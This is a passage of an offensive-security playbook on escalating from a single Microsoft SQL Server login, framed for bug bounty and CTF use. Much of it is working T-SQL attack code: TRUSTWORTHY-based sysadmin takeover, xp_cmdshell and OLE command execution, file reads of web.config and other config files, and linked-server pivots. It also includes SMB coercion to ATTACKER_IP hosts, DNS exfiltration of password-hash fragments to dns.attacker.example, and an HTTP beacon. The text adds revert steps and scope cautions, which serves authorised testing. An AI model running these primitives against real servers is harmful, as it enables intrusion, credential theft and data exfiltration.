- **impacket-mssqlclient / mssqlclient.py** — the field-default Linux TDS client; SQL shell with built-ins `enable_xp_cmdshell`, `enum_impersonate`, `enum_links`, `enum_db/logins`, `xp_cmdshell`; flags `-windows-auth`, `-k`, `-port`, `-db`, `-hashes`.
- **sqlcmd** — Microsoft's native CLI; present on Windows hosts (post-shell win), parameterized `-S/-U/-P/-Q`.
- **netexec (nxc) / crackmapexec** — `mssql` protocol module for validation, spraying, `(Pwn3d!)` sysadmin detection.
- **Responder / ntlmrelayx (impacket)** — capture and relay ends of Phase 7; ntlmrelayx's MSSQL protocol client closes the relay-into-MSSQL loop.
- **Coercer** — automates coercion primitives against a host (observed: a coercer + ntlmrelayx combo).
- **hashcat** — NTLMv2 (mode 5600) and Kerberoast (13100) cracking for Phase 7/8 outputs.
- **Metasploit** — mssql_login scanner and auxiliary modules for high-volume validation when the program allows.
- References: Microsoft Learn pages for xp_cmdshell, EXECUTE AS, and linked servers (upstream-verified for this page).

## Appendix B — Quick reference

```sql
-- role fork
SELECT IS_SRVROLEMEMBER('sysadmin');
-- xp_cmdshell enable/revert
EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
-- impersonation
EXECUTE AS LOGIN = 'sa'; ... REVERT;
-- linked server exec
EXEC ('exec xp_cmdshell ''whoami''') AT "PRIMARY";
-- coerce NTLM
EXEC xp_dirtree '\\ATTACKER_IP\share',1,1;  /  BULK INSERT t FROM '\\ATTACKER_IP\f';
-- login harvest (privileged)
SELECT name FROM sys.sql_logins;
```

## Supplement — the post-credential escalation ladder as TTP (added 2026-11-19)

*Focus: the decision tree from a single working SQL login. Each rung is a question — what to check, in what order, and why — a primitive that answers it, and an evidence standard: the exact observation that upgrades "I can run this" into a defensible finding. The CVE-light rule applies: the primitives below are the product; patch-gated memory-corruption bugs get one line at the end.*

The ladder in one sentence: **orient (version/role/ownership) → escalate in-engine (impersonation, ownership-chain/TRUSTWORTHY) → reach the OS (xp_cmdshell, then the OLE/CLR/Agent/external-script fallbacks) → reach other data (OPENROWSET/OPENDATASOURCE, linked servers, file reads) → reach the network (coerced NTLM, DNS/HTTP egress) → account for what you tripped and what you cannot see (ERRORLOG/default-trace, Always Encrypted/TDE).** Never skip the orient step — every later choice is gated on version and role, and a mis-ordered ladder burns audit events you did not need to spend.

### S1 — Orientation: the three questions that order everything

Before any escalation, answer version, role, and ownership. These three queries decide which rungs even exist on this target.

```sql
-- (1) VERSION — feature-availability map (external scripts need 2016+, newer OLE/CLR defaults differ)
SELECT SERVERPROPERTY('ProductVersion'), SERVERPROPERTY('ProductLevel'),
       SERVERPROPERTY('Edition'), SERVERPROPERTY('IsClustered'),
       SERVERPROPERTY('MachineName'), SERVERPROPERTY('InstanceName');

-- (2) ROLE — the escalation fork, widest grant first
SELECT IS_SRVROLEMEMBER('sysadmin')       AS sysadmin,      -- 1 = Phase 4 now
       IS_SRVROLEMEMBER('securityadmin')  AS securityadmin, -- can GRANT CONTROL SERVER / create logins
       IS_SRVROLEMEMBER('serveradmin')    AS serveradmin,
       IS_SRVROLEMEMBER('setupadmin')     AS setupadmin,    -- can add linked servers
       IS_SRVROLEMEMBER('bulkadmin')      AS bulkadmin;     -- enough for BULK INSERT coercion (Phase 7)

-- effective server-level permissions of the current login (the real answer, not just role flags)
SELECT * FROM fn_my_permissions(NULL, 'SERVER')
  ORDER BY permission_name;         -- look for CONTROL SERVER, IMPERSONATE ANY LOGIN,
                                    -- ALTER ANY LOGIN, ALTER ANY SERVER ROLE, ALTER ANY CREDENTIAL
-- per-database (run USE <db> first)
SELECT * FROM fn_my_permissions(NULL, 'DATABASE');  -- CONTROL / IMPERSONATE / db_owner membership
SELECT IS_MEMBER('db_owner'), IS_MEMBER('db_ddladmin');
```

**(3) Ownership chain / TRUSTWORTHY — the quiet sysadmin path that bypasses role checks entirely.** `db_owner` on a database whose `TRUSTWORTHY` bit is ON, owned by a sysadmin login, is a full server takeover without ever being granted a server role — because a module in a TRUSTWORTHY db can `EXECUTE AS OWNER` and that owner's authority escapes the database. This is the single most-missed in-engine escalation; check it before touching the OS.

```sql
-- find TRUSTWORTHY databases owned by a high-privilege principal
SELECT d.name, d.is_trustworthy_on, SUSER_SNAME(d.owner_sid) AS owner
  FROM sys.databases d WHERE d.is_trustworthy_on = 1;
-- if you own one (db_owner) and its owner is sysadmin, escalate:
USE victimdb;
CREATE PROCEDURE dbo.go WITH EXECUTE AS OWNER AS
  EXEC sp_addsrvrolemember 'yourlogin','sysadmin';   -- DESTRUCTIVE — revert with sp_dropsrvrolemember
EXEC dbo.go;
SELECT IS_SRVROLEMEMBER('sysadmin');   -- now 1
```

**Evidence standard for S1:** capture `ProductVersion` + the role/permission result set verbatim; for the TRUSTWORTHY path, capture `is_trustworthy_on=1` + owner + the before/after `IS_SRVROLEMEMBER` pair, and record the `sp_dropsrvrolemember` revert you ran. The finding is "a db_owner on `victimdb` reaches sysadmin via TRUSTWORTHY" — not "I am sysadmin".

### S2 — Impersonation target selection (extends Phase 5)

Phase 5 impersonates `sa`; the fuller TTP is to *rank every reachable principal* and pick the shortest path. `EXECUTE AS LOGIN` is server-scoped, `EXECUTE AS USER` is database-scoped, and grants hide at both levels.

```sql
-- server-level IMPERSONATE grantees, ranked by what they buy you
-- (class 101 = server principal; major_id is the login being impersonated)
SELECT pr.name AS grantee, pr2.name AS target_login, p.permission_name
  FROM sys.server_permissions p
  JOIN sys.server_principals pr  ON p.grantee_principal_id = pr.principal_id
  JOIN sys.server_principals pr2 ON p.major_id = pr2.principal_id
  WHERE p.permission_name = 'IMPERSONATE' AND p.class = 101;
-- database-level impersonation (run per db) — often the only one granted
SELECT DISTINCT dp.name AS grantee, dp2.name AS target_user, perm.permission_name
  FROM sys.database_permissions perm
  JOIN sys.database_principals dp  ON perm.grantee_principal_id = dp.principal_id
  JOIN sys.database_principals dp2 ON perm.major_id = dp2.principal_id
  WHERE perm.permission_name = 'IMPERSONATE';
```

Selection order: impersonate a **sysadmin login** (done — Phase 4 applies) > a login with **CONTROL SERVER** or **ALTER ANY LOGIN** (grant yourself in, or add a sysadmin) > **dbo of a TRUSTWORTHY db** (S1 path) > any login that owns a linked-server mapping (Phase 6). Chain impersonations when needed — `EXECUTE AS` nests; walk back with `REVERT` once per hop.

```sql
EXECUTE AS LOGIN = 'app_svc';          -- hop 1
  EXECUTE AS LOGIN = 'dba_jobrunner';  -- hop 2 (if app_svc can impersonate it)
    SELECT IS_SRVROLEMEMBER('sysadmin');
  REVERT;
REVERT;
```

**Evidence standard:** the grant table (`enum_impersonate` output or the queries above) + `ORIGINAL_LOGIN()`/`SUSER_NAME()` captured *inside* the impersonated context proving the context switch, + the specific capability it unlocked. `ORIGINAL_LOGIN()` is the honest attribution anchor — it survives nested `EXECUTE AS` and shows the triager exactly which login you started from.

### S3 — xp_cmdshell gating and the blocked-by-policy ladder (extends Phase 4)

Phase 4 enables xp_cmdshell in the clean case. The TTP is the *fallback ladder* for when it is blocked, and knowing which gate you hit:

- **`RECONFIGURE` vs `RECONFIGURE WITH OVERRIDE`** — plain `RECONFIGURE` refuses values outside the configured valid range; policy-hardened servers set a run-value ceiling that makes `sp_configure 'xp_cmdshell',1; RECONFIGURE` throw. `WITH OVERRIDE` pushes past the range check but still needs CONTROL SERVER. If even that errors, the block is above sp_configure (see below).
- **Policy-level blocks** — Surface Area Configuration / Policy-Based Management facets, or a logon trigger, can re-disable or deny the proc regardless of config. Read the error: "blocked … as part of the security configuration" = the component flag (fixable by sp_configure); "The EXECUTE permission was denied" = a grant problem (impersonate a principal that has it, S2); a policy/trigger rejection names neither.

Fallback ladder when xp_cmdshell stays blocked, in reach-for order:

1. **sp_OACreate (OLE Automation)** — S4 below. Different sp_configure flag (`'Ole Automation Procedures'`), so xp_cmdshell-only hardening misses it.
2. **sp_execute_external_script** — the Python/R path already in the Ports cheat-sheet; needs Machine Learning Services installed *and* `'external scripts enabled'`.
3. **CLR assembly** — `CREATE ASSEMBLY` from a hex blob + a `[SqlProcedure]` that shells out; needs `'clr enabled'` and either TRUSTWORTHY/`UNSAFE` or an asymmetric-key signature. Heavier, survives when the xp_* family is stripped.
4. **SQL Agent job** — if Agent is running, create a job step of subsystem `CmdExec` or `PowerShell` and run it on demand; executes as the Agent service account or a proxy. Needs `sysadmin` or `SQLAgentOperatorRole`.
5. **The signed-proc bypass** — on some builds a Microsoft-signed system proc (e.g. `sp_MSdeletefoldercontents`) reaches OS actions even while a direct `xp_cmdshell` call is refused, because disabling one feature flag does not revoke the signed proc's path. Treat as version-specific; verify before relying on it.

**Evidence standard:** the exact block error string (it classifies the gate), the fallback you used, its own enable statements + revert, and a single innocuous proof command (`whoami` / `hostname`). Never run a destructive OS command for proof.

### S4 — sp_OACreate: the OLE fallback path (new)

OLE Automation gives OS execution through a *different* config flag than xp_cmdshell — the reason hardening guides disable both.

```sql
-- gate (DESTRUCTIVE — revert after)
EXEC sp_configure 'show advanced options', 1;      RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1;  RECONFIGURE;
-- run a command (WScript.Shell.Run returns an exit code, NOT stdout)
DECLARE @sh INT, @rc INT;
EXEC sp_OACreate 'WScript.Shell', @sh OUTPUT;
EXEC sp_OAMethod  @sh, 'Run', @rc OUTPUT,
     'cmd.exe /c whoami > C:\Windows\Temp\o.txt', 0, 1;   -- 0=hidden, 1=wait
EXEC sp_OADestroy @sh;
-- read the captured stdout back (file read runs as the service account; see S7)
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\Windows\Temp\o.txt', SINGLE_CLOB) AS x;
-- revert
EXEC sp_configure 'Ole Automation Procedures', 0;  RECONFIGURE;
EXEC sp_configure 'show advanced options', 0;      RECONFIGURE;
```

The `Run` method hands back only a return code — capturing output means redirect-to-file then read it back (above), or an OLE HTTP object for egress (S9). Inspect OLE failures with `sp_OAGetErrorInfo @sh`. **Caveat (upstream):** never drive OLE Automation procedures from CLR objects — Microsoft documents that it can crash the instance; on a production bounty target, prefer the file-redirect pattern and keep the object lifetime short.

**Evidence standard:** the config exchange + the `sp_OACreate`/`sp_OAMethod` sequence + the `whoami` content read back from the temp file + the temp-file cleanup (`DEL` via the same channel) + both reverts.

### S5 — OPENROWSET / OPENDATASOURCE: ad-hoc cross-instance reads (new)

When you want another instance's data (or a second path to your own) without a persistent linked server, ad-hoc distributed queries are the primitive. Gate: `'Ad Hoc Distributed Queries'`.

```sql
EXEC sp_configure 'show advanced options', 1;        RECONFIGURE;   -- DESTRUCTIVE
EXEC sp_configure 'Ad Hoc Distributed Queries', 1;   RECONFIGURE;

-- read a remote instance with harvested creds
SELECT * FROM OPENROWSET('SQLNCLI',
       'Server=198.51.100.20;UID=sa;PWD=Passw0rd!;',
       'SELECT name FROM master.sys.sql_logins');

-- OPENDATASOURCE — inline four-part name, same idea without the provider-string query
SELECT * FROM OPENDATASOURCE('SQLNCLI',
       'Server=198.51.100.20;UID=sa;PWD=Passw0rd!').master.sys.databases;
```

Two high-value moves: **(a) loopback-to-self escalation** — `OPENROWSET('SQLNCLI','Server=localhost;Trusted_Connection=yes;', 'SELECT IS_SRVROLEMEMBER(''sysadmin'')')` re-authenticates to the *same* instance as the SQL **service account**, which is frequently sysadmin even when your interactive login is not; if it returns 1, you can run privileged statements through the nested query. **(b) cross-instance command relay** — wrap a remote `EXEC master..xp_cmdshell` in the provider-string query when the far instance has it enabled. Revert the config flag when done.

**Evidence standard:** the gate exchange + the OPENROWSET/OPENDATASOURCE statement + the returned rows proving cross-context read (e.g. the self-loopback `sysadmin=1`, or the remote `@@SERVERNAME` differing from the local one) + revert.

### S6 — Linked-server pivots: rpc out, mappings, and the double-hop limit (extends Phase 6)

Phase 6 runs the `EXEC ... AT` chain; the TTP is enumerating *which* links are weaponizable and understanding why the double-hop rules differ from interactive Windows auth.

```sql
-- the real link inventory: data-access + rpc_out flags + how each authenticates
SELECT s.name, s.product, s.data_access, s.is_rpc_out_enabled,
       s.is_remote_login_enabled, ll.remote_name AS maps_to
  FROM sys.servers s
  LEFT JOIN sys.linked_logins ll ON s.server_id = ll.server_id
  WHERE s.is_linked = 1;
```

Rules that decide the method: **`OPENQUERY(link,'...')` needs only `data_access=1`** (read/run a query under the link's mapping). **`EXEC('...') AT link` needs `is_rpc_out_enabled=1`** — the "rpc out" flag is the one that turns a read-only link into code execution on the far side. `maps_to` tells you the privilege you inherit remotely: a link mapping to `sa` is a remote sysadmin for free.

**The crawl:** links point to instances that have their *own* links. Pivot and re-enumerate `sys.servers` at each hop (`SELECT * FROM OPENQUERY(link,'SELECT name FROM sys.servers WHERE is_linked=1')`) until a hop lands on a sysadmin mapping. This is the classic "link chain" takeover and is usually where cross-domain reach comes from.

**Double-hop / delegation limit — the key distinction.** A linked server configured with a *stored SQL-login mapping* (`maps_to` is a real login) executes under that credential on hop 2 with **no Kerberos delegation required** — it works from any host. A link set to *"made using the login's current security context"* (self-mapping) under **Windows auth** hits the classic double-hop wall: hop 2 arrives as `NT AUTHORITY\ANONYMOUS LOGON` and fails unless the service account is trusted for (constrained) delegation to the remote SPN. The failure signature is literally `Login failed for user 'NT AUTHORITY\ANONYMOUS LOGON'`. So: self-mapped Windows links are reliable only where delegation is configured; SQL-login-mapped links always pivot. `EXEC AT` is *not* the interactive double-hop — the mapping credential is applied server-side, which is exactly why a privileged mapping is so dangerous.

**Evidence standard:** the `sys.servers`/`sys.linked_logins` inventory showing `data_access`/`is_rpc_out_enabled`/`maps_to`, the remote `SELECT SUSER_SNAME(),@@SERVERNAME` proving which principal you became on which box, and — for a chain — the per-hop server names. For an ANONYMOUS-LOGON failure, capture the error string so the report distinguishes "link exists but delegation blocks it" from "link is exploitable".

### S7 — File-read primitives: OPENROWSET(BULK) (new)

A SQL login can often read arbitrary files the **service account** can read, no OS shell needed — the quiet primitive for grabbing config/connection-string files.

```sql
-- whole file as one varchar(max) value in column "BulkColumn"
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS f;
-- Unicode source → SINGLE_NCLOB (nvarchar); binary/XML → SINGLE_BLOB (varbinary)
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\app\appsettings.json', SINGLE_NCLOB) AS f;
```

Scope and gates: the read runs as the SQL service account, so you get exactly its filesystem reach (frequently the whole app tree and often more). `BULK ... SINGLE_*` needs `ADMINISTER BULK OPERATIONS` (server-level) or `bulkadmin` — the same role that enables the Phase 7 coercion, so if BULK INSERT coercion worked, file read works too. Highest-value targets: `web.config`/`appsettings.json` connection strings (lateral creds), `*.kdbx`/export files, the SQL `ERRORLOG` file itself (S10), and IIS `applicationHost.config`.

**Evidence standard:** the statement + enough of `BulkColumn` to prove the read (redact secrets — quote the key name and first/last few chars of a connection string, never the full password), and the file path. Reading one proof file is sufficient; do not bulk-exfiltrate a directory.

### S8 — Hash theft from the engine: the coercion-proc catalog (extends Phase 7)

Phase 7 names `xp_dirtree`/`BULK INSERT`. The full TTP is the *catalog* of UNC-touching primitives ranked by required privilege, because the lowest-privilege one that works is the one to use:

| Primitive | Min privilege | Note |
|---|---|---|
| `EXEC master..xp_dirtree '\\ATTACKER\x',1,1` | `public` (EXECUTE often granted) | undocumented FS-walker; the default go-to |
| `EXEC master..xp_fileexist '\\ATTACKER\x'` | `public` typically | single stat, quietest |
| `EXEC master..xp_subdirs '\\ATTACKER\x'` | `public` typically | sibling walker |
| `BULK INSERT t FROM '\\ATTACKER\x'` | `bulkadmin` | needs a target table; S1 flagged bulkadmin |
| `SELECT * FROM OPENROWSET(BULK '\\ATTACKER\x', SINGLE_CLOB) x` | `ADMINISTER BULK OPERATIONS` | no linked server needed |
| `BACKUP DATABASE/LOG ... TO DISK='\\ATTACKER\x'` | sysadmin, `db_owner`, **`db_backupoperator`** | **HIGH-IMPACT — data exfiltration, not coercion**: a completed backup transfers the whole database to your listener; remove from routine reach-for entirely |

Every one triggers **outbound authentication over SMB** to your listener — but the identity you capture is configuration-dependent, not guaranteed to be the configured service account: virtual accounts and LocalSystem authenticate as the **machine account** (`HOST$`), gMSA/domain-service accounts as themselves; a query error does NOT mean no outbound attempt occurred, and query success does NOT mean the listener was reached — correlate with listener telemetry, not SQL return values. Catch with Responder (capture → crack) or ntlmrelayx (relay → session); what you capture is a **NetNTLMv2 challenge-response — not the account's reusable NT hash** — crackable at hashcat mode 5600. Reach-for order follows the table: start at the `public`-level procs. The SMB-signing caveat and relay-vs-crack decision live in the [[ntlm]] unit.

**Evidence standard:** the statement + the Responder/ntlmrelayx capture line showing the service-account username and the originating instance IP — the two together prove *this* SQL instance coerced out. Report the hash's existence; never leave a captured response out of the write-up, and never post the raw challenge-response in the report body. Report impact in exactly one of three states — **captured**, **relayed**, **cracked** — never collapse them ("password compromise" claims from a bare capture are the classic overstatement). For clustered instances, attribute by listener source IP + timestamp correlation: the source may be an active cluster node, not the address you queried.

### S9 — DNS and HTTP egress channels (new)

When outbound SMB (445) is firewalled, the coercion primitives still resolve hostnames — and OLE still speaks HTTP. Two blind-exfil / egress-test channels:

```sql
-- DNS: the UNC host is resolved before the SMB connect, so a lookup leaves even if 445 is blocked.
-- Encode a datum into the label to exfiltrate it blind:
DECLARE @d VARCHAR(128) = (SELECT TOP 1 LEFT(password_hash,16) FROM sys.sql_logins);
EXEC ('master..xp_dirtree ''\\' + @d + '.dns.attacker.example\x''');   -- watch your authNS logs
-- also xp_fileexist for a single quiet A-record lookup confirming egress at all

-- HTTP: OLE HTTP client (needs the S4 OLE gate) — exfil or beacon without SMB/DNS
DECLARE @h INT, @r INT;
EXEC sp_OACreate 'MSXML2.ServerXMLHTTP', @h OUTPUT;
EXEC sp_OAMethod @h, 'open', NULL, 'GET', 'http://beacon.attacker.example/ping', false;
EXEC sp_OAMethod @h, 'send';
EXEC sp_OAGetProperty @h, 'status', @r OUTPUT;   -- 200 = HTTP egress open
EXEC sp_OADestroy @h;
```

Egress-channel decision: SMB coercion (S8) is the highest-value (yields a crackable/relayable hash) but most-filtered; DNS almost always escapes and proves egress + enables blind data exfil; HTTP via OLE needs the OLE gate but tunnels through web proxies. Test cheapest-that-proves-the-point first; a single `xp_fileexist` to a logging resolver is the least-noisy egress confirmation.

**Evidence standard:** your own authoritative-DNS or HTTP-listener log line (timestamp, source IP, the encoded label / path) correlated to the exact statement and time you sent it. The listener log *is* the proof the data left the engine; the statement alone is not.

### S10 — Evidence of prior abuse: ERRORLOG and the default trace (new)

Two always-on sources tell you what already happened on this instance — other actors, prior config changes, and (critically) what *your* steps just logged. Read them to deconflict and to scope your own footprint.

```sql
-- ERRORLOG: config changes, failed/successful logins, startup options.
-- param order: (log#, 1=SQL log, search1, search2)
EXEC master..xp_readerrorlog 0, 1, N'xp_cmdshell';      -- prior enable/disable events
EXEC master..xp_readerrorlog 0, 1, N'Login', N'failed'; -- spray/lateral-movement evidence
EXEC master..xp_readerrorlog 0, 1, N'Configuration option';  -- every sp_configure RECONFIGURE

-- Default trace: object creation, sp_configure, Audit events (on unless disabled)
DECLARE @p NVARCHAR(260);
SELECT @p = CAST(value AS NVARCHAR(260)) FROM fn_trace_getinfo(DEFAULT) WHERE property = 2;
SELECT TOP 200 StartTime, DatabaseName, LoginName, HostName, ApplicationName, TextData
  FROM fn_trace_gettable(@p, DEFAULT)
  WHERE TextData LIKE '%xp_cmdshell%' OR TextData LIKE '%sp_configure%'
     OR TextData LIKE '%ASSEMBLY%' OR TextData LIKE '%OLE Automation%'
  ORDER BY StartTime DESC;
```

`xp_readerrorlog` is sysadmin-gated (the documented `sp_readerrorlog` wants `VIEW SERVER STATE`); the default trace reader wants `ALTER TRACE`/sysadmin. Why this is a rung, not an afterthought: it reveals whether another actor already enabled xp_cmdshell (deconfliction), gives defenders-eye evidence for the report, and — most practically — shows you exactly which of *your* sp_configure/CREATE ASSEMBLY actions are now sitting in the trace, so your "leave it as found" cleanup (reverts, dropped procs, deleted temp files) is complete and honest.

**Evidence standard:** quote the relevant trace/ERRORLOG rows with timestamps when citing prior abuse; when documenting your own footprint, list every event your steps generated alongside the reverts that address them.

### S11 — Encryption blind spots: Always Encrypted and TDE (new)

Two features that look like data protection but behave very differently against a live SQL login — know which is a real barrier and which is theatre for your threat model.

- **TDE (Transparent Data Encryption)** is **not** a barrier to a post-credential attacker. It encrypts data *at rest* (the MDF/LDF files and backups); a working SQL login reads fully decrypted rows, because the engine decrypts transparently on every page read. TDE only matters if your primitive is **file theft**: if you exfiltrate the `.mdf`/`.bak` (e.g. via S8 `BACKUP ... TO DISK` to your UNC, or S7 file read of a backup), you cannot open it without the **DEK** → which is protected by the **server certificate in `master`** → protected by the DMK/service master key. To make a stolen backup readable you must also steal that certificate and its private key (`BACKUP CERTIFICATE ... WITH PRIVATE KEY (FILE=..., ENCRYPTION BY PASSWORD=...)` to a UNC). So: owning the login beats TDE outright; stealing files means stealing the cert too.

- **Always Encrypted** *is* a genuine blind spot. The engine only ever holds ciphertext — the Column Encryption Key is unwrapped by the **Column Master Key**, which lives client-side (cert store, Key Vault, HSM). A sysadmin login querying an Always-Encrypted column gets **ciphertext back**, period; the role does not grant decryption. The attacker's lever is *where the CMK lives*: if the CMK is a certificate in the SQL **host's** `CurrentUser`/`LocalMachine` store (a common misconfiguration), then **host-level** compromise (via your OS foothold from S3/S4) yields both the ciphertext and the key — decryption follows. If the CMK is in Key Vault/HSM the column stays opaque to you. Enclave-enabled configurations move some computation server-side but still do not hand the engine the plaintext at rest.

```sql
-- inventory encrypted surface before promising (or dismissing) impact
SELECT name, is_encrypted FROM sys.databases;                     -- TDE at rest
SELECT name FROM sys.certificates WHERE pvt_key_encryption_type_desc <> 'NO_PRIVATE_KEY';
SELECT c.name AS col, t.name AS tbl, c.encryption_type_desc       -- Always Encrypted columns
  FROM sys.columns c JOIN sys.tables t ON c.object_id = t.object_id
  WHERE c.encryption_type IS NOT NULL;
SELECT name, key_store_provider_name FROM sys.column_master_keys;  -- CMK location = your lever
```

**Evidence standard:** state the barrier honestly in the report. For TDE: "post-credential read is unaffected; file-theft impact depends on also capturing the server certificate" + the `is_encrypted` + cert inventory. For Always Encrypted: capture a column returning ciphertext under your login to prove the protection holds, then report CMK location (`key_store_provider_name`) as the residual risk — "columns are opaque to a SQL login; a CMK in the host certificate store means OS compromise defeats it" is the defensible, non-overclaimed finding.

### CTF notes — where this ladder shows up on boxes vs. bounty

The post-credential ladder is a staple of HTB/Proving-Grounds/OSCP-style AD boxes, usually in one of these shapes: **sa login → xp_cmdshell → `whoami /priv` shows `SeImpersonatePrivilege` → potato-class privesc to SYSTEM** (the single most common MSSQL box line); **low-priv login → `EXECUTE AS LOGIN='sa'`** where an IMPERSONATE grant was left on the app login; **linked-server crawl** from a DMZ instance to a domain instance mapping `sa`; **TRUSTWORTHY + db_owner → sysadmin** (S1); and **kerberoast `MSSQLSvc` → crack → login** or **silver ticket into the instance** (Phase 8). What differs under a bounty program: every `sp_configure` toggle is **DESTRUCTIVE** and needs a revert + disclosure (a CTF leaves xp_cmdshell on; a bounty must restore it); **no spraying at volume** against 1433; impersonation/linked-server pivots that cross into out-of-scope instances or domains are **scope violations** even though the technique works — enumerate the target *before* pivoting; and Always Encrypted/TDE are rarely worth deep exploitation in a bounty (file-theft chains are usually out of scope), where on a CTF the flag may well sit in a backup you decrypt. The ladder is identical; the restraint and the revert discipline are the bounty-only half.

### Current-year advisory note (CVE-light, per focus)

The 2026 SQL Server advisories are patch-gated memory-corruption bugs, not post-credential technique primitives: **CVE-2026-94511** (heap overflow, authenticated network RCE, SQL Server 2017–2025, November 2026 GDR) and **CVE-2026-96956** (stack overflow → SYSTEM elevation, October 2026) both require an existing authorized connection and a crafted payload — relevant only as a one-line "is the build patched?" check during S1 fingerprinting, confirmed against the MSRC Security Update Guide and the KB for the running build (`ProductVersion` from S1 maps to the patch level). They do not change the ladder above; the in-engine primitives are the durable craft.

*Supplement added 2026-11-19 (claude-opus-4-8). Primitives verified against Microsoft Learn primary docs (sp_OACreate / OLE Automation Procedures, OPENROWSET BULK rowset provider, EXECUTE AS, linked servers & ad-hoc distributed queries, default trace / fn_trace_gettable, Always Encrypted & TDE key hierarchy) and xp_readerrorlog usage notes; 2026 MSRC advisories (CVE-2026-94511, CVE-2026-96956) spot-checked against vendor update guidance — treat MSRC as authoritative over aggregators. Focus per brief: TTPs for finding and proving weaknesses from a single SQL login; CVEs older than ~1 year carry at most one line of historical context.*

---

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked hard and could not break is evidence; a checklist you ticked is not. For each claim below, record the method, the payloads, the result — and the boundary you did not cross, so any residual-risk statement stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A non-sysadmin login can reach OS execution | xp_cmdshell, OLE, CLR, external script, and Agent paths all fail or are config-gated and you cannot enable them (Phases 4, S3–S4) |
| An unprivileged login can escalate to sysadmin | No IMPERSONATE grants on sysadmin logins, no TRUSTWORTHY databases owned by sysadmin, no CONTROL SERVER / ALTER ANY LOGIN permissions (Phases 3, 5, S1–S2) |
| The service account's credential can be captured | All UNC-touching procs blocked or no outbound SMB reaches your listener; DNS egress also fails (Phases 7, S8–S9) |
| Linked servers extend trust to privileged remote logins | No linked servers exist, or all links map to least-privilege with rpc out disabled (Phase 6, S6) |
| A silver ticket can forge access to the instance | The service account is a gMSA (128-byte random password defeats kerberoast); or no MSSQLSvc SPN is registered (Phase 8) |
| Sensitive data is readable via file-read primitives | OPENROWSET BULK reads fail (no bulkadmin/ADMINISTER BULK OPERATIONS), or the service account's filesystem access is restricted to the data directories (S7) |
| The engine reveals internal state to low-privilege logins | `@@version`, `sys.databases`, `sys.sql_logins`, error messages, and the ERRORLOG all require privileges the test login lacks (Phases 1, 3, S10) |
| A web application's SQL injection reaches the full ladder | Stacked queries are blocked by the driver; UNION SELECT is the ceiling, and the backend login is not sysadmin (Phase 2b) |
| Configuration changes persist after the engagement | Every `sp_configure` revert was executed, every created object (proc, table, assembly) was dropped, every temp file was deleted; the ERRORLOG/default trace confirms no orphaned events (S10) |

The one claim you can rarely close from outside: **whether the SQL instance's TDS traffic is encrypted end-to-end or only to a TLS terminator.** `Encrypt=True` in the connection string forces TDS encryption, but a network-segment capture between the app tier and the instance is the only proof that plaintext T-SQL is not crossing the wire. Name it as a deployment requirement, not an application property.

## References

- Microsoft Learn — xp_cmdshell server configuration option: https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option
- Microsoft Learn — xp_cmdshell (Transact-SQL): https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql
- Microsoft Learn — EXECUTE AS (Transact-SQL): https://learn.microsoft.com/en-us/sql/t-sql/statements/execute-as-transact-sql
- Microsoft Learn — Extending Database Impersonation by Using EXECUTE AS: https://learn.microsoft.com/en-us/sql/relational-databases/security/authentication-access/extending-database-impersonation-by-using-execute-as
- Microsoft Learn — TRUSTWORTHY database property: https://learn.microsoft.com/en-us/sql/relational-databases/security/trustworthy-database-property
- Microsoft Learn — Linked Servers (Database Engine): https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine
- Microsoft Learn — OLE Automation Procedures server configuration option: https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ole-automation-procedures-server-configuration-option
- Microsoft Learn — sp_OACreate (Transact-SQL): https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-oacreate-transact-sql
- Microsoft Learn — OPENROWSET (Transact-SQL): https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql
- Microsoft Learn — Always Encrypted: https://learn.microsoft.com/en-us/sql/relational-databases/security/encryption/always-encrypted-database-engine
- Microsoft Learn — Transparent Data Encryption (TDE): https://learn.microsoft.com/en-us/sql/relational-databases/security/encryption/transparent-data-encryption
- Microsoft Learn — RPC and RPC Out on a linked server (archived blog): https://learn.microsoft.com/en-us/archive/blogs/jason_howell/what-is-the-rpc-and-rpc-out-option-on-a-sql-server-linked-server
- MSRC Security Update Guide — CVE-2026-94511 (SQL Server RCE, November 2026): https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-94511
- MSRC Security Update Guide — CVE-2026-96956 (SQL Server elevation of privilege, October 2026): https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-96956
- MSRC Security Update Guide — CVE-2026-54118 (SQL Server RCE, Critical): https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-54118
- MSRC Security Update Guide — CVE-2026-26116 (SQL Server EoP): https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-26116
- NetSPI — How to Hack Database Links in SQL Server: https://www.netspi.com/blog/technical-blog/network-pentesting/how-to-hack-database-links-in-sql-server/
- NetSPI — Hacking SQL Server Stored Procedures Part 1: (un)Trustworthy Databases: https://www.netspi.com/blog/technical-blog/network-penetration-testing/hacking-sql-server-stored-procedures-part-1-untrustworthy-databases/
- IBM X-Force — Databases Beware: Abusing Microsoft SQL Server with SQLRecon: https://www.ibm.com/think/x-force/databases-beware-abusing-microsoft-sql-server-with-sqlrecon
- Redgate Simple Talk — How to Close SQL Server Operational Blind Spots (Linked Servers, DMVs, and KILL Command Security Risks): https://www.red-gate.com/simple-talk/databases/sql-server/how-to-close-sql-server-operational-blind-spots-linked-servers-dmvs-and-kill-command-security-risks-fixes/
- impacket mssqlclient.py source (flags: -windows-auth, -k, -port, -db, -hashes, -command): https://github.com/fortra/impacket
